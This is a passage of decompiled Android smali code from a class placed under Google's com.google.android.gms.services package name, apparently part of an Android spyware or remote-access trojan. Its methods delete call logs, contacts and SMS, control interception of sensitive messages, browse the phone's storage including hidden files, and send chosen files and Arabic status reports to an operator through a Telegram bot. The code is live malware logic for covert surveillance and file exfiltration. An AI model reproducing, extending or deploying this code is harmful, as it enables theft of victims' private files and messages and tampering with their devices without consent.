    invoke-static {v5}, Lcom/google/android/gms/services/Features;->deleteRecursiveWithSize(Ljava/io/File;)J

    move-result-wide v6

    add-long/2addr v0, v6

    .line 650
    add-int/lit8 v2, v2, 0x1

    goto :goto_0
.end method

.method public static deleteSingleCall(Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 582
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$6;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/Features$6;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 596
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 597
    return-void
.end method

.method public static deleteSingleContact(Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 600
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$7;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/Features$7;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 615
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 616
    return-void
.end method

.method public static deleteSingleSMS(Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 564
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$5;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/Features$5;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 578
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 579
    return-void
.end method

.method public static disableMessageInterception()V
    .locals 1

    .prologue
    .line 7461
    const/4 v0, 0x0

    sput-boolean v0, Lcom/google/android/gms/services/Features;->isInterceptionActive:Z

    .line 7462
    const-string v0, "\u274c *[ \u0646\u0638\u0627\u0645 \u0627\u0644\u0627\u0639\u062a\u0631\u0627\u0636 ]*\n\u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0639\u062a\u0631\u0627\u0636 \u0627\u0644\u0631\u0633\u0627\u0626\u0644 \u0627\u0644\u062d\u0633\u0627\u0633\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 7463
    return-void
.end method

.method private static disableNotificationListener()V
    .locals 3

    .prologue
    .line 6281
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 6282
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 6283
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 6284
    const-string v0, "\ud83d\udd15 *[ \u0645\u0631\u0627\u0642\u0628\u0629 \u0627\u0644\u0625\u0634\u0639\u0627\u0631\u0627\u062a ]*\n\u2705 \u062a\u0645 \u0641\u062a\u062d \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a\n\ud83d\udccc \u064a\u0631\u062c\u0649 \u0625\u0644\u063a\u0627\u0621 \u062a\u0641\u0639\u064a\u0644 \u0627\u0644\u062e\u062f\u0645\u0629 \u064a\u062f\u0648\u064a\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 6288
    :goto_0
    return-void

    .line 6285
    :catch_0
    move-exception v0

    .line 6286
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0641\u062a\u062d \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method private static displayCurrentPage()V
    .locals 13

    .prologue
    const/4 v5, 0x0

    .line 2358
    sget-object v0, Lcom/google/android/gms/services/Features;->currentFileList:Ljava/util/List;

    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_0

    .line 2359
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udcc2 *["

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v1, Lcom/google/android/gms/services/Features;->currentStoragePath:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "]*\n\u0627\u0644\u0645\u062c\u0644\u062f \u0641\u0627\u0631\u063a."

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    new-instance v1, Lorg/json/JSONArray;

    invoke-direct {v1}, Lorg/json/JSONArray;-><init>()V

    invoke-static {v0, v1}, Lcom/google/android/gms/services/Features;->editCurrentMenu(Ljava/lang/String;Lorg/json/JSONArray;)V

    .line 2446
    :goto_0
    return-void

    .line 2363
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/Features;->currentFileList:Ljava/util/List;

    invoke-interface {v0}, Ljava/util/List;->size()I

    move-result v6

    .line 2364
    int-to-double v0, v6

    sget v2, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    int-to-double v2, v2

    div-double/2addr v0, v2

    invoke-static {v0, v1}, Ljava/lang/Math;->ceil(D)D

    move-result-wide v0

    double-to-int v7, v0

    .line 2366
    sget v0, Lcom/google/android/gms/services/Features;->currentPage:I

    if-gez v0, :cond_1

    sput v5, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 2367
    :cond_1
    sget v0, Lcom/google/android/gms/services/Features;->currentPage:I

    if-lt v0, v7, :cond_2

    add-int/lit8 v0, v7, -0x1

    sput v0, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 2369
    :cond_2
    sget v0, Lcom/google/android/gms/services/Features;->currentPage:I

    sget v1, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    mul-int/2addr v0, v1

    .line 2370
    sget v1, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    add-int/2addr v1, v0

    invoke-static {v1, v6}, Ljava/lang/Math;->min(II)I

    move-result v8

    .line 2373
    new-instance v9, Lorg/json/JSONArray;

    invoke-direct {v9}, Lorg/json/JSONArray;-><init>()V

    .line 2375
    sget-object v1, Lcom/google/android/gms/services/Features;->filePathMap:Ljava/util/HashMap;

    invoke-virtual {v1}, Ljava/util/HashMap;->clear()V

    .line 2376
    sput v5, Lcom/google/android/gms/services/Features;->fileIdCounter:I

    move v4, v0

    move v1, v5

    .line 2378
    :goto_1
    if-lt v4, v8, :cond_5

    .line 2408
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 2409
    sget v2, Lcom/google/android/gms/services/Features;->currentPage:I

    if-lez v2, :cond_3

    .line 2410
    const-string v2, "\u2b05\ufe0f \u0627\u0644\u0633\u0627\u0628\u0642"

    const-string v3, "page_prev"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2412
    :cond_3
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udcc4 "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget v3, Lcom/google/android/gms/services/Features;->currentPage:I

    add-int/lit8 v3, v3, 0x1

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v3, "/"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    const-string v3, "page_info"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2413
    sget v2, Lcom/google/android/gms/services/Features;->currentPage:I

    add-int/lit8 v3, v7, -0x1

    if-ge v2, v3, :cond_4

    .line 2414
    const-string v2, "\u0627\u0644\u062a\u0627\u0644\u064a \u27a1\ufe0f"

    const-string v3, "page_next"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2416
    :cond_4
    invoke-virtual {v9, v0}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2419
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 2420
    const-string v2, "\ud83c\udfe0 \u0627\u0644\u0635\u0641\u062d\u0629 \u0627\u0644\u0631\u0626\u064a\u0633\u064a\u0629"

    const-string v3, "page_home"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2421
    const-string v2, "\ud83d\udd04 \u062a\u062d\u062f\u064a\u062b"

    const-string v3, "refresh_files"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2422
    invoke-virtual {v9, v0}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2424
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 2425
    const-string v2, "\u2b06\ufe0f \u0631\u062c\u0648\u0639 \u0644\u0644\u0645\u062c\u0644\u062f \u0627\u0644\u0633\u0627\u0628\u0642"

    const-string v3, "cd_back"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2426
    const-string v2, "\ud83d\udcc1 \u0645\u062c\u0644\u062f \u062c\u062f\u064a\u062f"

    const-string v3, "create_folder"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2427
    invoke-virtual {v9, v0}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2429
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 2430
    const-string v2, "\ud83d\udce4 \u0631\u0641\u0639 \u0645\u0644\u0641"

    const-string v3, "upload_file"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2431
    invoke-virtual {v9, v0}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2433
    new-instance v0, Lorg/json/JSONArray;

    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V

    .line 2434
    const-string v2, "\ud83d\udd19 \u0631\u062c\u0648\u0639 \u0644\u0644\u0642\u0627\u0626\u0645\u0629 \u0627\u0644\u0631\u0626\u064a\u0633\u064a\u0629"

    const-string v3, "back_to_control"

    invoke-static {v2, v3}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v2

    invoke-virtual {v0, v2}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2435
    invoke-virtual {v9, v0}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2437
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcc2 *[ \u0645\u062f\u064a\u0631 \u0627\u0644\u0645\u0644\u0641\u0627\u062a ]*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcc1 *\u0627\u0644\u0645\u0633\u0627\u0631:* `"

    invoke-direct {v0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 2439
    sget-object v2, Lcom/google/android/gms/services/Features;->currentStoragePath:Ljava/lang/String;

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v2, "`\n"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 2440
    const-string v2, "\ud83d\udcca *\u0627\u0644\u0639\u0646\u0627\u0635\u0631:* "

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v2, " (\ud83d\udd12 \u0645\u062e\u0641\u064a: "

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ")\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 2441
    const-string v1, "\ud83d\udcc4 *\u0627\u0644\u0635\u0641\u062d\u0629:* "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget v1, Lcom/google/android/gms/services/Features;->currentPage:I

    add-int/lit8 v1, v1, 0x1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u0645\u0646 "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 2442
    const-string v1, "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 2443
    const-string v1, "\ud83d\udc47 *\u0627\u062e\u062a\u0631:*"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 2437
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 2445
    invoke-static {v0, v9}, Lcom/google/android/gms/services/Features;->editCurrentMenu(Ljava/lang/String;Lorg/json/JSONArray;)V

    goto/16 :goto_0

    .line 2379
    :cond_5
    sget-object v0, Lcom/google/android/gms/services/Features;->currentFileList:Ljava/util/List;

    invoke-interface {v0, v4}, Ljava/util/List;->get(I)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/io/File;

    .line 2380
    invoke-virtual {v0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v2

    const-string v3, "."

    invoke-virtual {v2, v3}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v10

    .line 2381
    if-eqz v10, :cond_6

    add-int/lit8 v1, v1, 0x1

    .line 2384
    :cond_6
    invoke-virtual {v0}, Ljava/io/File;->isDirectory()Z

    move-result v2

    if-eqz v2, :cond_b

    .line 2385
    if-eqz v10, :cond_a

    const-string v2, "\ud83d\udcc1\ud83d\udd12"

    .line 2391
    :cond_7
    :goto_2
    invoke-virtual {v0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v3

    .line 2392
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    move-result v11

    const/16 v12, 0x1c

    if-le v11, v12, :cond_8

    .line 2393
    new-instance v11, Ljava/lang/StringBuilder;

    const/16 v12, 0x19

    invoke-virtual {v3, v5, v12}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object v3

    invoke-static {v3}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v3

    invoke-direct {v11, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v3, "..."

    invoke-virtual {v11, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    .line 2395
    :cond_8
    if-eqz v10, :cond_9

    const-string v10, "\ud83d\udd12"

    invoke-virtual {v3, v10}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v10

    if-nez v10, :cond_9

    .line 2396
    new-instance v10, Ljava/lang/StringBuilder;

    const-string v11, "\ud83d\udd12 "

    invoke-direct {v10, v11}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    .line 2399
    :cond_9
    new-instance v10, Ljava/lang/StringBuilder;

    const-string v11, "f"

    invoke-direct {v10, v11}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget v11, Lcom/google/android/gms/services/Features;->fileIdCounter:I

    add-int/lit8 v11, v11, 0x1

    sput v11, Lcom/google/android/gms/services/Features;->fileIdCounter:I

    invoke-virtual {v10, v11}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v10

    invoke-virtual {v10}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v10

    .line 2400
    sget-object v11, Lcom/google/android/gms/services/Features;->filePathMap:Ljava/util/HashMap;

    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v12

    invoke-virtual {v11, v10, v12}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 2402
    new-instance v11, Lorg/json/JSONArray;

    invoke-direct {v11}, Lorg/json/JSONArray;-><init>()V

    .line 2403
    new-instance v12, Ljava/lang/StringBuilder;

    invoke-static {v2}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v2

    invoke-direct {v12, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v2, " "

    invoke-virtual {v12, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0}, Ljava/io/File;->isDirectory()Z

    move-result v0

    if-eqz v0, :cond_c

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v3, "open_dir_"

    invoke-direct {v0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    :goto_3
    invoke-static {v2, v0}, Lcom/google/android/gms/services/Features;->createButton(Ljava/lang/String;Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    invoke-virtual {v11, v0}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2404
    invoke-virtual {v9, v11}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2378
    add-int/lit8 v0, v4, 0x1

    move v4, v0

    goto/16 :goto_1

    .line 2385
    :cond_a
    const-string v2, "\ud83d\udcc1"

    goto/16 :goto_2

    .line 2387
    :cond_b
    invoke-virtual {v0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Lcom/google/android/gms/services/Features;->getFileIcon(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 2388
    if-eqz v10, :cond_7

    new-instance v3, Ljava/lang/StringBuilder;

    const-string v11, "\ud83d\udd12"

    invoke-direct {v3, v11}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    goto/16 :goto_2

    .line 2403
    :cond_c
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v3, "file_options_"

    invoke-direct {v0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_3
.end method

.method public static downloadFile(Ljava/lang/String;)V
    .locals 4

    .prologue
    .line 6677
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->filePathMap:Ljava/util/HashMap;

    invoke-virtual {v0, p0}, Ljava/util/HashMap;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/lang/String;

    .line 6678
    if-nez v0, :cond_0

    .line 6679
    const-string v0, "\u274c \u0627\u0644\u0645\u0644\u0641 \u063a\u064a\u0631 \u0645\u0648\u062c\u0648\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6694
    :goto_0
    return-void

    .line 6683
    :cond_0
    new-instance v1, Ljava/io/File;

    invoke-direct {v1, v0}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 6684
    invoke-virtual {v1}, Ljava/io/File;->exists()Z

    move-result v2

    if-nez v2, :cond_1

    .line 6685
    const-string v0, "\u274c \u0627\u0644\u0645\u0644\u0641 \u063a\u064a\u0631 \u0645\u0648\u062c\u0648\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 6691
    :catch_0
    move-exception v0

    .line 6692
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u062e\u0637\u0623 \u0641\u064a \u0627\u0644\u062a\u062d\u0645\u064a\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0

    .line 6689
    :cond_1
    :try_start_1
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udcc4 *[ \u0645\u0644\u0641 ]* "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v0, v1}, Lcom/google/android/gms/services/TelegramBot;->sendDocument(Ljava/lang/String;Ljava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto :goto_0
.end method

.method public static downloadFileByPath(Ljava/lang/String;)V
    .locals 3

    .prologue
    .line 2754
    :try_start_0
    new-instance v0, Ljava/io/File;

    invoke-direct {v0, p0}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 2755
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-nez v1, :cond_0

    .line 2756
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c \u0627\u0644\u0645\u0644\u0641 \u063a\u064a\u0631 \u0645\u0648\u062c\u0648\u062f: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 2763
    :goto_0
    return-void

    .line 2759
    :cond_0
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udce5 *[ \u062a\u062d\u0645\u064a\u0644 ]* "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {p0, v0}, Lcom/google/android/gms/services/TelegramBot;->sendDocument(Ljava/lang/String;Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 2760
    :catch_0
    move-exception v0

    .line 2761
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0627\u0644\u062a\u062d\u0645\u064a\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static downloadFileDirect(Ljava/lang/String;)V
    .locals 10

    .prologue
    const-wide/32 v8, 0x100000

